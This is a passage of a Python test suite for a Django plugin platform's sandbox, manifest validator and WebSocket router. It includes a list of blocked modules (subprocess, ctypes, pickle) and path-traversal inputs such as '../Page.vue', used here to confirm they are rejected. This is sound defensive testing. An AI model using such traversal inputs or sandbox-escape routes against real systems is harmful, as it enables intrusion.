        from src.apps.plugin.core.sandbox import _PluginImportFinder, enter_plugin_context, exit_plugin_context
        enter_plugin_context('p1', [])
        try:
            finder = _PluginImportFinder()
            with self.assertRaises(ImportError):
                finder.find_spec('src.apps.plugin.core.sandbox', None, None)
        finally:
            exit_plugin_context()

    def test_import_finder_allows_third_party_blocked_module(self):
        """已授权第三方导入栈内禁止模块应放行。"""
        from src.apps.plugin.core.sandbox import (
            _PluginImportFinder, _third_party_caller,
            enter_plugin_context, exit_plugin_context,
        )
        enter_plugin_context('p1', ['package.import'])
        try:
            finder = _PluginImportFinder()
            token = _third_party_caller.set(True)
            try:
                result = finder.find_spec('threading', None, None)
                self.assertIsNone(result)
            finally:
                _third_party_caller.reset(token)
        finally:
            exit_plugin_context()

    def test_import_finder_always_blocks_critical_modules(self):
        """关键模块即使第三方导入栈也应被阻止。"""
        from src.apps.plugin.core.sandbox import (
            _PluginImportFinder, _third_party_caller,
            enter_plugin_context, exit_plugin_context,
        )
        enter_plugin_context('p1', ['package.import'])
        try:
            finder = _PluginImportFinder()
            token = _third_party_caller.set(True)
            try:
                with self.assertRaises(ImportError):
                    finder.find_spec('subprocess', None, None)
                with self.assertRaises(ImportError):
                    finder.find_spec('ctypes', None, None)
                with self.assertRaises(ImportError):
                    finder.find_spec('pickle', None, None)
            finally:
                _third_party_caller.reset(token)
        finally:
            exit_plugin_context()

    def test_import_finder_plugin_code_still_blocked(self):
        """插件代码导入禁止模块仍应被阻止。"""
        from src.apps.plugin.core.sandbox import (
            _PluginImportFinder, enter_plugin_context, exit_plugin_context,
        )
        enter_plugin_context('p1', ['package.import'])
        try:
            finder = _PluginImportFinder()
            with self.assertRaises(ImportError):
                finder.find_spec('threading', None, None)
        finally:
            exit_plugin_context()

    def test_import_finder_third_party_without_permission_still_blocked(self):
        """无权限时第三方导入禁止模块仍应被阻止。"""
        from src.apps.plugin.core.sandbox import (
            _PluginImportFinder, _third_party_caller,
            enter_plugin_context, exit_plugin_context,
        )
        enter_plugin_context('p1', [])
        try:
            finder = _PluginImportFinder()
            token = _third_party_caller.set(True)
            try:
                with self.assertRaises(ImportError):
                    finder.find_spec('threading', None, None)
            finally:
                _third_party_caller.reset(token)
        finally:
            exit_plugin_context()


class PluginLoaderTests(BaseTestCase):
    """PluginLoader 行为测试：manifest 校验、发现、缓存与注册。"""

    def setUp(self):
        """重置单例并构造独立 PluginLoader 实例。"""
        super().setUp()
        _reset_singletons()
        from src.apps.plugin.core.loader import PluginLoader
        self.loader = PluginLoader()

    def _validate_v2_manifest(self, manifest):
        """补齐 v2 必填字段后校验 manifest。"""
        manifest = dict(manifest)
        manifest.setdefault('api_version', 2)
        manifest.setdefault('sdk_version', '^3.0')
        return self.loader._validate_manifest(manifest)

    def _builtin_plugin_dir(self, plugin_id: str) -> str:
        """按插件 id 在内置插件根（含分组子模块嵌套）中定位插件目录。

        Args:
            plugin_id (str): 插件 id（与磁盘目录 basename 一致）

        Returns:
            插件目录绝对路径

        Raises:
            FileNotFoundError: 内置根下不存在该插件目录时抛出
        """
        from django.conf import settings
        for plugin_dir in self.loader.discover_plugin_dirs(str(settings.BUILTIN_PLUGINS_DIR)):
            if os.path.basename(plugin_dir) == plugin_id:
                return plugin_dir
        raise FileNotFoundError(f"内置插件目录不存在: {plugin_id}")

    def test_validate_manifest_group_whitelist(self):
        """group 声明必须落在宿主白名单内。"""
        manifest = {'id': 'group-check', 'name': 'G', 'version': '1', 'permissions': [], 'group': 'auth'}
        self._validate_v2_manifest(manifest)

        manifest['group'] = 'not-a-group'
        with self.assertRaises(ValueError) as ctx:
            self._validate_v2_manifest(manifest)
        self.assertIn('无效的插件分组声明', str(ctx.exception))

    def test_discover_plugin_dirs_edge_shapes(self):
        """嵌套发现：平铺命中、组内一层命中、带点目录与根级散文件跳过。"""
        import shutil
        import tempfile
        root = tempfile.mkdtemp()
        try:
            os.makedirs(os.path.join(root, 'flat-plugin'))
            with open(os.path.join(root, 'flat-plugin', 'plugin.yaml'), 'w', encoding='utf-8') as fh:
                fh.write('id: flat-plugin\n')
            os.makedirs(os.path.join(root, 'my.group'))
            os.makedirs(os.path.join(root, 'group', 'nested-plugin'))
            with open(os.path.join(root, 'group', 'nested-plugin', 'plugin.yaml'), 'w', encoding='utf-8') as fh:
                fh.write('id: nested-plugin\n')
            os.makedirs(os.path.join(root, 'group', 'no-manifest'))
            with open(os.path.join(root, 'loose.yaml'), 'w', encoding='utf-8') as fh:
                fh.write('id: loose\n')
            dirs = self.loader.discover_plugin_dirs(root)
            names = sorted(os.path.basename(d) for d in dirs)
            self.assertEqual(names, ['flat-plugin', 'nested-plugin'])
        finally:
            shutil.rmtree(root, ignore_errors=True)

    def tearDown(self):
        """测试后重置单例，避免污染其他用例。"""
        super().tearDown()
        _reset_singletons()

    def test_singleton(self):
        """重复构造应返回同一单例实例。"""
        from src.apps.plugin.core.loader import PluginLoader
        l2 = PluginLoader()
        self.assertIs(self.loader, l2)

    def test_setup_plugin_venv_rejects_dependency_install_failure(self):
        """依赖安装失败应拒绝加载。"""
        from src.apps.plugin.core.loader import plugin_venv_manager

        with patch.object(plugin_venv_manager, 'dependency_lock') as lock, \
             patch.object(plugin_venv_manager, 'has_venv', return_value=True), \
             patch.object(
                 plugin_venv_manager,
                 'install_requirements',
                 return_value=(False, 'timeout'),
             ):
            lock.return_value.__enter__.return_value = None
            lock.return_value.__exit__.return_value = False
            with self.assertRaisesRegex(
                RuntimeError,
                '隔离依赖安装失败: timeout',
            ):
                self.loader._setup_plugin_venv('p1', '/tmp/p1')

    def test_setup_plugin_venv_rejects_venv_creation_failure(self):
        """虚拟环境创建失败应拒绝加载。"""
        from src.apps.plugin.core.loader import plugin_venv_manager

        with patch.object(plugin_venv_manager, 'dependency_lock') as lock, \
             patch.object(plugin_venv_manager, 'has_venv', return_value=False), \
             patch.object(
                 plugin_venv_manager,
                 'create_venv',
                 return_value=(False, 'disk full'),
             ):
            lock.return_value.__enter__.return_value = None
            lock.return_value.__exit__.return_value = False
            with self.assertRaisesRegex(
                RuntimeError,
                '创建隔离环境失败: disk full',
            ):
                self.loader._setup_plugin_venv('p1', '/tmp/p1')

    def test_find_plugin_class_removes_only_its_stale_backend_submodules(self):
        """重加载只清理自身过期 backend 子模块，不动无关模块。"""
        from types import ModuleType
        from src.plugin_sdk.hooks import (
            _DECLARED_HOOKS,
            declared_hooks_for_module,
        )

        plugin_id = 'reload-safe-plugin'
        module_name = f'plugins.{plugin_id}.backend'
        stale_child_name = f'{module_name}.hooks'
        unrelated_name = f'plugins.{plugin_id}-tools.backend'
        sys.modules[stale_child_name] = ModuleType(stale_child_name)
        sys.modules[unrelated_name] = ModuleType(unrelated_name)
        _DECLARED_HOOKS[stale_child_name].append({
            'type': 'route',
            'path': '/stale',
            'handler': lambda request: request,
            'handler_name': 'stale',
        })

        with tempfile.TemporaryDirectory() as temp_dir:
            backend_dir = os.path.join(temp_dir, 'backend')
            os.makedirs(backend_dir)
            init_path = os.path.join(backend_dir, '__init__.py')
            with open(init_path, 'w', encoding='utf-8') as handle:
                handle.write(
                    'from src.plugin_sdk.service import PluginService\n'
                    "plugin = PluginService('reload-safe-plugin')\n"
                )
            try:
                plugin_class = self.loader._find_plugin_class(
                    plugin_id,
                    backend_dir,
                    {'id': plugin_id, 'name': 'Reload safe', 'version': '1.0.0'},
                    sandbox_disabled=True,
                    permissions=[],
                )
                self.assertIsNotNone(plugin_class)
                self.assertNotIn(stale_child_name, sys.modules)
                self.assertIn(unrelated_name, sys.modules)
                self.assertEqual(declared_hooks_for_module(module_name), [])
            finally:
                for loaded_module_name in tuple(sys.modules):
                    if loaded_module_name == module_name or loaded_module_name.startswith(f'{module_name}.'):
                        del sys.modules[loaded_module_name]
                sys.modules.pop(unrelated_name, None)
                _DECLARED_HOOKS.pop(stale_child_name, None)

    def test_discover_plugins(self):
        """发现插件目录应跳过非目录条目。"""
        with patch('os.path.isdir', return_value=True), \
             patch('os.listdir', return_value=['plugin1', 'plugin2', 'file.txt']), \
             patch('os.path.isfile', return_value=True):
            result = self.loader.discover_plugins('/tmp/plugins')
            self.assertEqual(len(result), 2)
            self.assertIn('plugin1', result)
            self.assertIn('plugin2', result)

    def test_discover_plugins_uses_directory_cache(self):
        """目录发现应使用缓存减少扫描。"""
        with tempfile.TemporaryDirectory() as root:
            plugin_dir = os.path.join(root, 'plugin1')
            os.makedirs(plugin_dir)
            with open(os.path.join(plugin_dir, 'plugin.yaml'), 'w', encoding='utf-8') as f:
                f.write('id: plugin1\nname: Plugin 1\nversion: 1.0.0\n')

            with patch('os.listdir', wraps=os.listdir) as mock_listdir:
                first = self.loader.discover_plugins(root)
                second = self.loader.discover_plugins(root)

        self.assertEqual(first, ['plugin1'])
        self.assertEqual(second, ['plugin1'])
        # 嵌套感知发现每次调用都会先对根目录 listdir 计算签名（含一层子目录
        # 信息）；首次调用额外扫描一次根目录，第二次命中缓存不再扫描。
        root_calls = [call for call in mock_listdir.call_args_list if call.args == (root,)]
        self.assertEqual(len(root_calls), 3)

    def test_discover_plugins_dir_not_exists(self):
        """目录不存在时应返回空列表。"""
        with patch('os.path.isdir', return_value=False):
            result = self.loader.discover_plugins('/tmp/nonexistent')
            self.assertEqual(result, [])

    def test_discover_plugins_no_manifest(self):
        """无 manifest 的目录应被跳过。"""
        with patch('os.path.isdir', return_value=True), \
             patch('os.listdir', return_value=['plugin1']), \
             patch('os.path.isfile', return_value=False):
            result = self.loader.discover_plugins('/tmp/plugins')
            self.assertEqual(result, [])

    def test_load_manifest_success(self):
        """manifest 加载应解析出 id。"""
        manifest_content = (
            'id: test-plugin\nname: Test Plugin\nversion: 1.0.0\n'
            'api_version: 2\nsdk_version: ^3.0\n'
        )
        with patch('os.path.isfile', return_value=True), \
             patch('builtins.open', mock_open(read_data=manifest_content)):
            manifest = self.loader.load_manifest('/tmp/plugin')
            self.assertEqual(manifest['id'], 'test-plugin')

    def test_load_manifest_uses_file_cache_and_returns_copy(self):
        """manifest 缓存应返回副本避免污染。"""
        with tempfile.TemporaryDirectory() as root:
            plugin_dir = os.path.join(root, 'plugin1')
            os.makedirs(plugin_dir)
            manifest_path = os.path.join(plugin_dir, 'plugin.yaml')
            with open(manifest_path, 'w', encoding='utf-8') as f:
                f.write(
                    'id: plugin1\nname: Plugin 1\nversion: 1.0.0\n'
                    'api_version: 2\nsdk_version: ^3.0\npermissions: []\n'
                )

            with patch('builtins.open', wraps=open) as mock_open:
                first = self.loader.load_manifest(plugin_dir)
                first['name'] = 'mutated'
                second = self.loader.load_manifest(plugin_dir)

        self.assertEqual(second['name'], 'Plugin 1')
        mock_open.assert_called_once_with(manifest_path, 'r', encoding='utf-8')

    def test_loader_caches_are_bounded(self):
        """发现与 manifest 缓存应有界并逐出旧条目。"""
        from src.apps.plugin.core.loader import MAX_DISCOVERY_CACHE_ENTRIES, MAX_MANIFEST_CACHE_ENTRIES

        for index in range(MAX_DISCOVERY_CACHE_ENTRIES + 5):
            self.loader._put_bounded_cache(
                self.loader._discovery_cache,
                f'/tmp/plugins-{index}',
                {'signature': (index, 0), 'entries': []},
                MAX_DISCOVERY_CACHE_ENTRIES,
            )
        for index in range(MAX_MANIFEST_CACHE_ENTRIES + 5):
            self.loader._put_bounded_cache(
                self.loader._manifest_cache,
                f'/tmp/plugins-{index}/plugin.yaml',
                {'signature': (index, 0), 'manifest': {}},
                MAX_MANIFEST_CACHE_ENTRIES,
            )

        self.assertLessEqual(len(self.loader._discovery_cache), MAX_DISCOVERY_CACHE_ENTRIES)
        self.assertLessEqual(len(self.loader._manifest_cache), MAX_MANIFEST_CACHE_ENTRIES)
        self.assertNotIn('/tmp/plugins-0', self.loader._discovery_cache)
        self.assertNotIn('/tmp/plugins-0/plugin.yaml', self.loader._manifest_cache)

    def test_load_manifest_missing_file(self):
        """manifest 文件缺失应抛 ValueError。"""
        with patch('os.path.isfile', return_value=False):
            with self.assertRaises(ValueError):
                self.loader.load_manifest('/tmp/plugin')

    def test_load_manifest_missing_required_field(self):
        """缺少必填字段应抛 ValueError。"""
        with patch('os.path.isfile', return_value=True), \
             patch('builtins.open', mock_open(read_data='id: test-plugin')):
            with self.assertRaises(ValueError):
                self.loader.load_manifest('/tmp/plugin')

    def test_validate_manifest_valid(self):
        """合法 manifest 应通过校验。"""
        manifest = {
            'id': 'test-plugin',
            'name': 'Test',
            'version': '1.0',
            'permissions': perm_decls(
                'node.info',
                'event.subscribe',
                'node.action',
                'node.action.critical',
            ),
            'events': ['plugin:test'],
            'node_actions': [{
                'name': 'act1',
                'handler': 'handle',
                'needs_signature': True,
                'channel': 'command',
            }],
        }
        self._validate_v2_manifest(manifest)

    def test_validate_manifest_rejects_plugin_terminal_channel(self):
        """插件不得注册宿主保留的 terminal 物理通道。"""
        manifest = {
            'id': 'test-plugin',
            'name': 'Test',
            'version': '1.0.0',
            'permissions': [
                {'permission': 'node.action', 'purpose': 'test', 'effect': 'test'},
                {'permission': 'node.action.critical', 'purpose': 'test', 'effect': 'test'},
            ],
            'node_actions': [{
                'name': 'stream',
                'handler': 'handle_stream',
                'direction': 'node_to_panel',
                'needs_signature': True,
                'channel': 'terminal',
            }],
        }
        with self.assertRaisesRegex(ValueError, '系统保留通道'):
            self._validate_v2_manifest(manifest)

    def test_validate_manifest_rejects_bidirectional_telemetry_channel(self):
        """telemetry 只能回传，不能通过 bidirectional 绕过控制通道治理。"""
        manifest = {
            'id': 'test-plugin',
            'name': 'Test',
            'version': '1.0.0',
            'permissions': [
                {'permission': 'node.action', 'purpose': 'test', 'effect': 'test'},
                {'permission': 'node.action.critical', 'purpose': 'test', 'effect': 'test'},
            ],
            'node_actions': [{
                'name': 'metric_control',
                'handler': 'handle_metric_control',
                'direction': 'bidirectional',
                'needs_signature': True,
                'channel': 'telemetry',
            }],
        }
        with self.assertRaisesRegex(ValueError, '只允许节点回传'):
            self._validate_v2_manifest(manifest)

    def test_valid_permissions_comes_from_plugin_permission_registry(self):
        """合法权限集合应来自插件权限注册表。"""
        from src.apps.plugin.core.loader import VALID_PERMISSIONS
        from src.apps.plugin.permissions import PLUGIN_PERMISSIONS

        self.assertEqual(VALID_PERMISSIONS, set(PLUGIN_PERMISSIONS.keys()))

    def test_validate_manifest_requires_permission_purpose_and_effect(self):
        """权限缺少用途与影响声明应被拒绝。"""
        manifest = {
            'id': 'test',
            'name': 'T',
            'version': '1',
            'permissions': ['node.info'],
        }
        with self.assertRaises(ValueError) as ctx:
            self._validate_v2_manifest(manifest)
        self.assertIn('插件权限缺少用途或影响声明', str(ctx.exception))

    def test_validate_manifest_allows_string_permissions_with_requirement_details(self):
        """字符串权限配合 requirement 声明应放行。"""
        manifest = {
            'id': 'test',
            'name': 'T',
            'version': '1',
            'permissions': ['node.info'],
            'permission_requirements': {
                'node.info': {
                    'purpose': {'zh-CN': '读取节点基础信息'},
                    'effect': {'zh-CN': '插件可以展示节点信息'},
                },
            },
        }
        self._validate_v2_manifest(manifest)

    def test_auth_core_capabilities_are_not_plugin_manifests(self):
        """认证核心能力不得以插件 manifest 形式存在。"""
        for plugin_id in ('2fa-core', 'captcha-core', 'oauth2-core'):
            with self.assertRaises(FileNotFoundError):
                self._builtin_plugin_dir(plugin_id)

        for plugin_id in ('2fa-totp', 'captcha-traditional', 'oauth2-github'):
            manifest = self.loader.load_manifest(self._builtin_plugin_dir(plugin_id))
            dependency_ids = [item.get('id') for item in manifest.get('dependencies') or []]
            self.assertNotIn('2fa-core', dependency_ids)
            self.assertNotIn('captcha-core', dependency_ids)
            self.assertNotIn('oauth2-core', dependency_ids)

    def test_traditional_captcha_manifest_declares_runtime_boundaries(self) -> None:
        """校验传统验证码插件的声明式 Challenge 缓存边界。"""
        manifest = self.loader.load_manifest(self._builtin_plugin_dir('captcha-traditional'))
        matching_namespaces = [
            item
            for item in manifest.get('cache_namespaces') or []
            if item.get('name') == 'challenge'
        ]
        self.assertEqual(len(matching_namespaces), 1)
        challenge_namespace = matching_namespaces[0]
        self.assertEqual(
            {'get', 'set', 'delete'},
            set(challenge_namespace.get('operations') or []),
        )
        self.assertEqual(challenge_namespace.get('default_ttl_seconds'), 300)
        self.assertEqual(challenge_namespace.get('max_ttl_seconds'), 900)
        self.assertEqual(challenge_namespace.get('loss_tolerance'), 'acceptable')
        self.assertEqual(challenge_namespace.get('recovery'), 'refresh_challenge')
        self.assertTrue(challenge_namespace.get('sensitive'))

    def test_validate_manifest_invalid_id(self):
        """非法 id 应被拒绝。"""
        manifest = {'id': 'test plugin!', 'name': 'T', 'version': '1'}
        with self.assertRaises(ValueError):
            self._validate_v2_manifest(manifest)

    def test_validate_manifest_invalid_permission(self):
        """非法权限应被拒绝。"""
        manifest = {
            'id': 'test', 'name': 'T', 'version': '1',
            'permissions': ['invalid_perm']
        }
        with self.assertRaises(ValueError):
            self._validate_v2_manifest(manifest)

    def test_validate_manifest_wildcard_permission(self):
        """通配权限声明应放行。"""
        manifest = {
            'id': 'test', 'name': 'T', 'version': '1',
            'permissions': perm_decls('node.*')
        }
        self._validate_v2_manifest(manifest)

    def test_validate_manifest_file_path_permission_prefix(self):
        """file.path 前缀权限应放行。"""
        manifest = {
            'id': 'test', 'name': 'T', 'version': '1',
            'permissions': perm_decls('file.path:/tmp')
        }
        self._validate_v2_manifest(manifest)

    def test_validate_manifest_api_routes_require_permission(self):
        """API 路由缺少权限声明应被拒绝。"""
        manifest = {
            'id': 'test', 'name': 'T', 'version': '1',
            'api_routes': [{'path': 'x', 'handler': 'h'}],
        }
        with self.assertRaises(ValueError):
            self._validate_v2_manifest(manifest)

    def test_validate_manifest_signed_webhook_requires_exact_permission(self):
        """签名 webhook 路由需要精确权限。"""
        manifest = {
            'id': 'test', 'name': 'T', 'version': '1',
            'permissions': perm_decls('api.route'),
            'api_routes': [{
                'path': 'webhooks/repository',
                'handler': 'handle_webhook',
                'methods': ['POST'],
                'authentication': 'signed_webhook',
                'max_body_bytes': 1024,
            }],
        }

        with self.assertRaisesRegex(ValueError, 'api.route.signed_webhook'):
            self._validate_v2_manifest(manifest)

    def test_validate_manifest_signed_webhook_rejects_non_post_method(self):
        """签名 webhook 路由仅允许 POST。"""
        manifest = {
            'id': 'test', 'name': 'T', 'version': '1',
            'permissions': perm_decls('api.route', 'api.route.signed_webhook'),
            'api_routes': [{
                'path': 'webhooks/repository',
                'handler': 'handle_webhook',
                'methods': ['GET', 'POST'],
                'authentication': 'signed_webhook',
                'max_body_bytes': 1024,
            }],
        }

        with self.assertRaisesRegex(ValueError, '仅允许 POST'):
            self._validate_v2_manifest(manifest)

    def test_validate_manifest_signed_webhook_requires_bounded_body(self):
        """签名 webhook 路由必须声明有界 body。"""
        manifest = {
            'id': 'test', 'name': 'T', 'version': '1',
            'permissions': perm_decls('api.route', 'api.route.signed_webhook'),
            'api_routes': [{
                'path': 'webhooks/repository',
                'handler': 'handle_webhook',
                'methods': ['POST'],
                'authentication': 'signed_webhook',
            }],
        }

        with self.assertRaisesRegex(ValueError, 'max_body_bytes'):
            self._validate_v2_manifest(manifest)

    def test_validate_manifest_signed_webhook_requires_verifier(self):
        """签名 webhook 路由必须声明校验器。"""
        manifest = {
            'id': 'test', 'name': 'T', 'version': '1',
            'permissions': perm_decls('api.route', 'api.route.signed_webhook'),
            'api_routes': [{
                'path': 'webhooks/repository',
                'handler': 'handle_webhook',
                'methods': ['POST'],
                'authentication': 'signed_webhook',
                'max_body_bytes': 1024,
            }],
        }

        with self.assertRaisesRegex(ValueError, 'webhook_verifier'):
            self._validate_v2_manifest(manifest)

    def test_validate_manifest_accepts_authenticated_route_policy(self):
        """authenticated 路由策略应放行。"""
        manifest = {
            'id': 'test', 'name': 'T', 'version': '1',
            'permissions': perm_decls('api.route'),
            'api_routes': [{
                'path': 'sso-ticket',
                'handler': 'issue_sso_ticket',
                'methods': ['POST'],
                'required_permission': 'authenticated',
            }],
        }

        self._validate_v2_manifest(manifest)

    def test_validate_manifest_node_actions_require_permission(self):
        """节点 action 缺少权限声明应被拒绝。"""
        manifest = {
            'id': 'test', 'name': 'T', 'version': '1',
            'node_actions': [{'name': 'act1', 'handler': 'handle'}],
        }
        with self.assertRaises(ValueError):
            self._validate_v2_manifest(manifest)

    def test_validate_manifest_frontend_requires_matching_permission(self):
        """前端组件需要匹配的权限声明。"""
        manifest = {
            'id': 'test', 'name': 'T', 'version': '1',
            'permissions': perm_decls('frontend.component'),
            'frontend': [{
                'name': 'Page',
                'type': 'page',
                'entry': 'Page.vue',
                'menu_title': 'Page',
                'menu_section': 'operations',
                'menu_parent': 'sample-operations',
                'menu_title_key': 'navigation.plugin.page',
                'menu_parent_title': '示例管理',
                'menu_parent_title_key': 'navigation.plugin.sampleOperations',
                'menu_parent_icon': 'mdi-rocket-launch',
                'menu_parent_order': 70,
            }],
        }
        with self.assertRaises(ValueError):
            self._validate_v2_manifest(manifest)

    def test_validate_manifest_menu_item_uses_frontend_page_without_entry(self):
        """menu_item 类型无需 entry 应放行。"""
        manifest = {
            'id': 'test', 'name': 'T', 'version': '1',
            'permissions': perm_decls('frontend.page'),
            'frontend': [{'name': 'Menu', 'type': 'menu_item', 'route': '/test/'}],
        }
        self._validate_v2_manifest(manifest)

    def test_validate_manifest_menu_item_requires_route(self):
        """menu_item 缺少 route 应被拒绝。"""
        manifest = {
            'id': 'test', 'name': 'T', 'version': '1',
            'permissions': perm_decls('frontend.page'),
            'frontend': [{'name': 'Menu', 'type': 'menu_item'}],
        }
        with self.assertRaises(ValueError):
            self._validate_v2_manifest(manifest)

    def test_register_from_manifest_registers_websocket_routes(self):
        """manifest 注册应登记 WebSocket 路由。"""
        from channels.generic.websocket import AsyncJsonWebsocketConsumer
        from src.apps.plugin.core.dynamic_ws_router import get_dynamic_ws_router

        class DummyPlugin(BasePlugin):
            """最小插件桩：作为注册载体。"""
            def on_load(self):
                """加载时无需初始化动作。"""
                pass

        class DummyConsumer(AsyncJsonWebsocketConsumer):
            """占位 consumer：仅用于验证路由登记。"""
            pass

        registry = PluginRegistry()
        self.create_plugin(name='ws-plugin', status='enabled')
        plugin = DummyPlugin()
        plugin.plugin_id = 'ws-plugin'
        plugin.plugin_name = 'WS Plugin'
        plugin.version = '1.0.0'
        plugin.set_context(PluginContext(
            plugin_id='ws-plugin',
            event_bus=EventBus(),
            registry=registry,
            permissions=['ws.route'],
            plugin_dir='/tmp/ws-plugin',
            sandbox_disabled=True,
        ))
        manifest = {
            'websocket_routes': [{
                'path': 'chat',
                'consumer': 'backend.consumer.DummyConsumer',
                'required_permission': 'allowAny',
            }],
        }

        with patch.object(self.loader, '_resolve_consumer_class', return_value=DummyConsumer):
            self.loader._register_from_manifest(plugin, manifest, register_callables=False)

        routes = get_dynamic_ws_router().get_all_routes()
        self.assertIs(routes['ws-plugin']['chat']['consumer_class'], DummyConsumer)

    def test_dynamic_ws_router_uses_routes_registered_after_app_creation(self):
        """App 创建后注册的路由应生效。"""
        from channels.generic.websocket import AsyncJsonWebsocketConsumer
        from channels.testing import WebsocketCommunicator
        from src.apps.plugin.core.dynamic_ws_router import DynamicWSRouter

        class AcceptConsumer(AsyncJsonWebsocketConsumer):
            """直接接受连接的占位 Consumer。"""
            async def connect(self):
                """接受连接。"""
                await self.accept()

        async def probe():
            """连接桩：注册路由后发起 WebSocket 连接。"""
            router = DynamicWSRouter([])
            app = router
            router.get_url_router()
            with patch.object(
                router,
                '_bound_plugin_consumer_asgi',
                side_effect=lambda _plugin_id, consumer, **_kwargs: consumer.as_asgi(),
            ):
                router.register_route('late-plugin', 'chat/<str:session_id>', AcceptConsumer)
                router.get_url_router()
            communicator = WebsocketCommunicator(app, '/api/plugins/late-plugin/ws/chat/demo-session')
            connected, _ = await communicator.connect(timeout=3)
            await communicator.disconnect()
            return connected

        self.assertTrue(asyncio.run(probe()))

    def test_plugin_websocket_without_auth_closes_with_4001(self):
        """无认证 WebSocket 连接应以 4001 关闭。"""
        from channels.generic.websocket import AsyncJsonWebsocketConsumer
        from channels.testing import WebsocketCommunicator
        from src.apps.plugin.core.dynamic_ws_router import DynamicWSRouter
        from src.middleware.JWTWebSocketMiddleware import JWTAuthMiddleware

        class AcceptConsumer(AsyncJsonWebsocketConsumer):
            """直接接受连接的占位 Consumer。"""
            async def connect(self):
                """接受连接。"""
                await self.accept()

        async def probe():
            """连接桩：不带认证发起 WebSocket 连接。"""
            router = DynamicWSRouter([])
            router.register_route('secure-plugin', 'chat/<str:session_id>', AcceptConsumer)
            communicator = WebsocketCommunicator(
                JWTAuthMiddleware(router),
                '/api/plugins/secure-plugin/ws/chat/demo-session',
            )
            connected, close_code = await communicator.connect(timeout=3)
            return connected, close_code

        connected, close_code = asyncio.run(probe())
        self.assertFalse(connected)
        self.assertEqual(close_code, 4001)

    def test_plugin_allow_any_websocket_defers_authentication_to_consumer(self):
        """allowAny 路由可由 Consumer 使用路径票据自行完成认证。"""
        from channels.generic.websocket import AsyncJsonWebsocketConsumer
        from channels.testing import WebsocketCommunicator
        from src.apps.plugin.core.dynamic_ws_router import DynamicWSRouter
        from src.middleware.JWTWebSocketMiddleware import JWTAuthMiddleware

        class TicketConsumer(AsyncJsonWebsocketConsumer):
            """模拟自行校验票据的公开入口 Consumer。"""

            async def connect(self):
                """仅在查询票据正确时接受连接。"""
                if self.scope.get('query_string') != b'proxy_token=valid':
                    await self.close(code=4403)
                    return
                await self.accept()

        async def probe():
            """连接桩：注册 allowAny 路由并携带票据连接。"""
            router = DynamicWSRouter([])
            router.register_route(
                'ticket-plugin',
                'proxy/<path:rest>',
                TicketConsumer,
                required_permission='allowAny',
            )
            communicator = WebsocketCommunicator(
                JWTAuthMiddleware(router),
                '/api/plugins/ticket-plugin/ws/proxy/socket?proxy_token=valid',
            )
            connected, _ = await communicator.connect(timeout=3)
            await communicator.disconnect()
            return connected

        self.assertTrue(asyncio.run(probe()))

    def test_plugin_websocket_accepts_valid_jwt_after_late_route_registration(self):
        """后注册路由应仍能接受合法 JWT。"""
        from channels.generic.websocket import AsyncJsonWebsocketConsumer
        from channels.testing import WebsocketCommunicator
        from src.apps.plugin.core.dynamic_ws_router import DynamicWSRouter
        from src.middleware.JWTWebSocketMiddleware import JWTAuthMiddleware
        from src.util.jwtUtils import generate_access_token

        class AcceptConsumer(AsyncJsonWebsocketConsumer):
            """直接接受连接的占位 Consumer。"""
            async def connect(self):
                """接受连接。"""
                await self.accept()

        async def probe():
            """连接桩：携带合法 JWT 连接后注册的路由。"""
            router = DynamicWSRouter([])
            app = JWTAuthMiddleware(router)
            router.get_url_router()
            with patch.object(
                router,
                '_bound_plugin_consumer_asgi',
                side_effect=lambda _plugin_id, consumer, **_kwargs: consumer.as_asgi(),
            ):
                router.register_route('secure-plugin', 'chat/<str:session_id>', AcceptConsumer)
                router.get_url_router()
            token = generate_access_token(1, 'admin')
            communicator = WebsocketCommunicator(
                app,
                f'/api/plugins/secure-plugin/ws/chat/demo-session?token={token}',
            )
            # 中间件在其他线程查用户禁用状态；TestCase 未提交事务对该线程不可见，
            # 这里显式让身份校验通过，聚焦「后注册路由仍能接受合法 JWT」。
            with patch.object(JWTAuthMiddleware, '_check_user_disabled', return_value=False):
                connected, _ = await communicator.connect(timeout=3)
            await communicator.disconnect()
            return connected

        self.assertTrue(asyncio.run(probe()))

    def test_dynamic_ws_route_rejects_redos_prone_path_converter(self):
        """WebSocket 路由应拒绝易引发 ReDoS 的路径转换器。"""
        from src.apps.plugin.core.dynamic_ws_router import _route_path_to_regex

        with self.assertRaises(ValueError):
            _route_path_to_regex('api/plugins/p/ws/files/<path:rest>/tail')
        with self.assertRaises(ValueError):
            _route_path_to_regex('api/plugins/p/ws/<str:item>/<int:item>')

    def test_validate_manifest_frontend_rejects_path_traversal(self):
        """前端 entry 路径穿越应被拒绝。"""
        manifest = {
            'id': 'test', 'name': 'T', 'version': '1',
            'permissions': perm_decls('frontend.page'),
            'frontend': [{'name': 'Page', 'type': 'page', 'entry': '../Page.vue'}],
        }
        with self.assertRaises(ValueError):
            self._validate_v2_manifest(manifest)

    def test_validate_manifest_frontend_rejects_extra_scripts(self):
        """宿主前端运行时禁止插件注入额外脚本资源，清单校验须同口径拒绝。"""
        manifest = {
            'id': 'test', 'name': 'T', 'version': '1',
            'permissions': perm_decls('frontend.page'),
            'frontend': [{
                'name': 'Page', 'type': 'page', 'entry': 'Page.vue',
                'scripts': ['Page.extra.js'],
            }],
        }
        with self.assertRaises(ValueError):
            self._validate_v2_manifest(manifest)

    def test_validate_manifest_frontend_allows_empty_scripts(self):
        """空 scripts 声明（如历史导出物）不视为违规，保持可加载。"""
        manifest = {
            'id': 'test', 'name': 'T', 'version': '1',
            'permissions': perm_decls('frontend.page'),
            'frontend': [{
                'name': 'Page', 'type': 'page', 'entry': 'Page.vue',
                'styles': ['Page.css'], 'scripts': [],
            }],
        }
        self._validate_v2_manifest(manifest)

    def test_validate_manifest_config_entry_requires_frontend_component_permission(self):
        """配置入口需要前端组件权限。"""
        manifest = {
            'id': 'test', 'name': 'T', 'version': '1',
            'permissions': [],
            'config_entry': {'name': 'Config', 'entry': 'Config.vue'},
        }
        with self.assertRaises(ValueError):
            self._validate_v2_manifest(manifest)

    def test_validate_manifest_config_entry_rejects_path_traversal(self):
        """配置入口路径穿越应被拒绝。"""
        manifest = {
            'id': 'test', 'name': 'T', 'version': '1',
            'permissions': perm_decls('frontend.component'),
            'config_entry': {'name': 'Config', 'entry': '../Config.vue'},
        }
        with self.assertRaises(ValueError):
            self._validate_v2_manifest(manifest)

    def test_validate_manifest_sandbox_disable_requires_permission(self):
        """关闭沙箱必须声明对应权限。"""
        manifest = {
            'id': 'test', 'name': 'T', 'version': '1',
            'disable_sandbox': True,
            'permissions': [],
        }
